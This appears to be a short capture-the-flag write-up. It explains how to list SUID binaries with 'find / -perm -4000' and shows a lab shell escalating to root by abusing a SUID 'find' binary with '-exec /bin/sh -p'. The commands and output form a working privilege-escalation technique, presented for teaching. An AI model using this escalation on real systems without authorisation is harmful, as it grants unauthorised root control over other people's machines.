## A classic way to quickly reveal SUID binaries on a target shell

In order to reveal all binaries on a target shell with the 's' bit (SUID) set, you can run this command:
```bash
find / -perm -4000 2>/dev/null
What this command does:
find -> uses the search tool find

/ -> performs the search across the entire root / directory

-perm -4000 -> searches for files only with the SUID bit set

2>/dev/null -> doesn't print "permission denied" errors on the screen during the search

Real-world example
This lets the attacker on the target shell search for binaries that have the 's' bit set, so they can be manipulated to get a root shell.

In order to find a privesc path, I performed the SUID binary search on the target shell:

```bash
www-data@ColddBox-Easy:/$ find / -perm -4000 2>/dev/null
/bin/su
/bin/ping6
/bin/ping
/bin/fusermount
/bin/umount
/bin/mount 
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/pkexec          <- clear possible privesc path 
/usr/bin/find            <- clear possible privesc path 
/usr/bin/sudo            <- clear possible privesc path 
/usr/bin/newgidmap
/usr/bin/newgrp
/usr/bin/at
/usr/bin/newuidmap
/usr/bin/chfn
/usr/bin/passwd
/usr/lib/openssh/ssh-keysign
/usr/lib/snapd/snap-confine
/usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
/usr/lib/eject/dmcrypt-get-device
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
```

Next, I exploited the /usr/bin/find binary to spawn a root shell:

```bash
www-data@ColddBox-Easy:/$ find . -exec /bin/sh -p \; -quit
# whoami
root
```

Why did this work?
/usr/bin/find having the SUID bit set was the misconfiguration here. find isn't a binary that should normally carry SUID.

The -p flag on /bin/sh preserves the elevated privileges (euid=0) instead of dropping them, which is what turns the spawned shell into a root shell.